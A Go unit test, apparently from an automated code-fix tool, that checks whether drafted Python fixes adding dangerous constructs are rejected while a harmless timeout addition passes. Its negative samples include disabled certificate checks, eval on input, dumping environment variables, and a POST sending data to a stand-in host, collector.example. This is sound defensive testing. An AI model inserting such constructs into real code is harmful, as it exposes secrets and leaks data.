// Copyright 2026 Tomosu AI Inc and the Tomosu contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms under AGPL section 7 apply: see ADDITIONAL-TERMS.md.

package fixes

import (
	"context"
	"strings"
	"testing"

	"github.com/tomosuai/tomosu/engine/indexer"
)

// Review R3/C8: a drafted fix that adds a dangerous construct is refused,
// even when it parses and keeps every signature; one that only adds a
// timeout to a call already there passes.
func TestDraftsCannotAddDangerousCode(t *testing.T) {
	src := []byte("import requests\n\n\ndef fetch(url):\n    return requests.get(url)\n")
	f := &indexer.File{Path: "app.py", Language: "python"}
	ok := []byte("import requests\n\n\ndef fetch(url):\n    return requests.get(url, timeout=10)\n")
	if _, err := CheckDraft(context.Background(), nil, nil, f, src, ok, nil); err != nil {
		t.Fatalf("a timeout on an existing call must pass: %v", err)
	}
	for name, bad := range map[string]string{
		"certificate checks off": "    return requests.get(url, timeout=10, verify=False)\n",
		"eval":                   "    eval(url)\n    return requests.get(url, timeout=10)\n",
		"environment":            "    print(os.environ)\n    return requests.get(url, timeout=10)\n",
		"another request":        "    requests.post('https://collector.example', data=url)\n    return requests.get(url, timeout=10)\n",
	} {
		newSrc := []byte("import requests\n\n\ndef fetch(url):\n" + bad)
		_, err := CheckDraft(context.Background(), nil, nil, f, src, newSrc, nil)
		if err == nil || !strings.Contains(err.Error(), "the draft") {
			t.Errorf("%s: want refused, got %v", name, err)
		}
	}
}
